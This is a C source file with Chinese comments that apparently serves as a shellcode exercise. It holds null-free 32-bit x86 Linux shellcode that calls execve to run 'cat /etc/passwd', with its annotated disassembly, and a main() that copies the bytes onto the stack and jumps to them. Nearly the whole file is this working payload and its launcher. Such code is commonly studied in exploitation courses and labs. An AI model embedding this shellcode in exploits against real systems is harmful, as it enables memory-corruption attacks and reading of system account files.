/*
 * cat_passwd_shellcode.c
 * 包含最终shellcode的验证程序
 *
 * shellcode功能: 执行 cat /etc/passwd
 *
 * 汇编代码对应的机器码 (已去除\x00):
 *
 * 31 d2                 xor    %edx,%edx
 * 52                    push   %edx
 * 68 73 73 77 64        push   $0x64777373    "sswd"
 * 68 63 2f 70 61        push   $0x61702f63    "c/pa"
 * 68 2f 2f 65 74        push   $0x74652f2f    "//et"
 * 89 e6                 mov    %esp,%esi
 * 52                    push   %edx
 * 68 2f 63 61 74        push   $0x7461632f    "/cat"
 * 68 2f 62 69 6e        push   $0x6e69622f    "/bin"
 * 89 e3                 mov    %esp,%ebx
 * 52                    push   %edx
 * 56                    push   %esi
 * 53                    push   %ebx
 * 89 e1                 mov    %esp,%ecx
 * 8d 42 0b              lea    0xb(%edx),%eax
 * cd 80                 int    $0x80
 */

#include <stdio.h>
#include <string.h>

char shellcode[] =
    "\x31\xd2"                  /* xor    %edx,%edx           */
    "\x52"                      /* push   %edx                */
    "\x68\x73\x73\x77\x64"      /* push   $0x64777373 "sswd"  */
    "\x68\x63\x2f\x70\x61"      /* push   $0x61702f63 "c/pa"  */
    "\x68\x2f\x2f\x65\x74"      /* push   $0x74652f2f "//et"  */
    "\x89\xe6"                  /* mov    %esp,%esi           */
    "\x52"                      /* push   %edx                */
    "\x68\x2f\x63\x61\x74"      /* push   $0x7461632f "/cat"  */
    "\x68\x2f\x62\x69\x6e"      /* push   $0x6e69622f "/bin"  */
    "\x89\xe3"                  /* mov    %esp,%ebx           */
    "\x52"                      /* push   %edx                */
    "\x56"                      /* push   %esi                */
    "\x53"                      /* push   %ebx                */
    "\x89\xe1"                  /* mov    %esp,%ecx           */
    "\x8d\x42\x0b"              /* lea    0xb(%edx),%eax      */
    "\xcd\x80";                 /* int    $0x80               */

int main()
{
    char buf[100];
    printf("Shellcode length: %u bytes\n", (unsigned int)sizeof(shellcode) - 1);
    printf("Executing shellcode to run: cat /etc/passwd\n\n");

    /* 将shellcode复制到栈上执行 */
    memcpy(buf, shellcode, sizeof(shellcode));
    ((void (*)())buf)();

    return 0;
}
